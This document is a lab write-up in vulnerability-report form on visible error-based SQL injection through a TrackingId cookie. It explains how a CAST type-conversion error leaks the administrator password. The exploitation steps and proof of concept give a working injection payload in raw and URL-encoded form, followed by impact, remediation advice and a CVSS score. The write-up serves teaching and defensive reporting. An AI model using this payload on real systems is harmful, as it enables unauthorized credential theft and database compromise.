# Title: Visible Error-Based SQL Injection

# **Description**

The application tracks users via a `TrackingId` cookie whose value is concatenated directly into a backend SQL query without parameterization. When the SQL query generates a runtime error, the database's verbose error message is included in the HTTP 500 response body — which the application forwards to the client without stripping.

This creates an **error-based data exfiltration** channel. By crafting a subquery that retrieves sensitive data and wrapping it in a `CAST()` call that forces a type conversion error (e.g., casting the password string to an integer), the attacker causes the database to embed the actual data value inside the error message:

```
invalid input syntax for type integer: "s3cur3p4ssw0rd"
```

The constraint is that the backend truncates oversized cookie values, so the original `TrackingId` must be cleared to leave room for the payload.

Original query:

```sql
SELECT * FROM tracking WHERE id = 'TRACKING_ID'
```

Injected query (after CAST error):

```sql
SELECT * FROM tracking WHERE id = ''||CAST((SELECT password FROM users LIMIT 1) AS int)--'
```

The `||` concatenates the subquery result into the `CAST()` call. The database attempts to cast the password string as an integer, fails, and emits the password in the error message.

# **Steps to Exploit**

1. Intercept a request to the home page in Burp Suite and send it to Repeater. Locate the `TrackingId` cookie.
2. Clear the existing `TrackingId` value and inject the following payload (URL-encoded):
   ```
   TrackingId='||CAST((SELECT password FROM users LIMIT 1) AS int)--
   ```
3. URL-encode the payload before sending to avoid a 400 Bad Request:
   ```
   TrackingId=%27||CAST((SELECT%20password%20FROM%20users%20LIMIT%201)AS%20int)--;
   ```
4. Send the request. The server returns an HTTP 500 Internal Server Error.
5. Read the raw response body. The database error message directly contains the administrator's password.

# **Proof of Concept**

**Payload (URL-encoded in Cookie header):**

```
TrackingId=%27||CAST((SELECT%20password%20FROM%20users%20LIMIT%201)AS%20int)--;
```

**Unencoded injection logic:**

```sql
'||CAST((SELECT password FROM users LIMIT 1) AS int)--
```

**Database error message leaked in HTTP 500 response:**

```
ERROR: invalid input syntax for type integer: "PASSWORD_HERE"
```

The plaintext password is printed verbatim by the database engine inside the error body.

**Screenshot 1 – HTTP request showing URL-encoded payload in the Cookie header:**

![Request with payload in Cookie](<images/Visible error-based SQL injection.png>)

**Screenshot 2 – HTTP 500 response body highlighting the extracted password in the error message:**

![500 response with leaked password](<images/Visible error-based SQL injection-1.png>)

# **Impact**

- Direct extraction of plaintext credentials from the database in a single request.
- Full compromise of the `administrator` account without any brute-force.
- Exposure of all data accessible by the database user running the query.
- Verbose error messages confirm database type (PostgreSQL) and internal query structure, enabling further enumeration.
- Serves as a stepping stone to full database dump, authentication bypass, or lateral movement.

# **Mitigation / Remediation**

1. Use **parameterized queries** (prepared statements) for all database interactions — never concatenate user input into SQL strings.
2. Disable verbose database error output in production. Return a generic error page to clients; log the full error server-side only.
3. Implement a Web Application Firewall (WAF) rule to detect SQL keywords (e.g., `CAST`, `SELECT`, `FROM`) in cookie values.
4. Apply the principle of least privilege to the database account — the tracking query user should have no access to the `users` table.
5. Conduct regular penetration testing and code reviews focused on all entry points that interact with the database.

# **CVSS Score**

CVSS v3.1 Score: **7.5 (High)**
Vector: `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`

# **CVSS Justification**

| Metric | Value | Reasoning |
|---|---|---|
| Attack Vector | Network | Exploitable remotely by modifying a cookie in any HTTP request |
| Attack Complexity | Low | Single crafted payload yields the password; no chaining or timing required |
| Privileges Required | None | The tracking cookie is set for all visitors, including unauthenticated users |
| User Interaction | None | Entirely attacker-driven; no victim action required |
| Scope | Unchanged | Impact confined to the application's own database and data |
| Confidentiality | High | Administrator password extracted in cleartext; full credential compromise |
| Integrity | None | No data modification observed during exfiltration |
| Availability | None | Application remains operational; only the error response is anomalous |
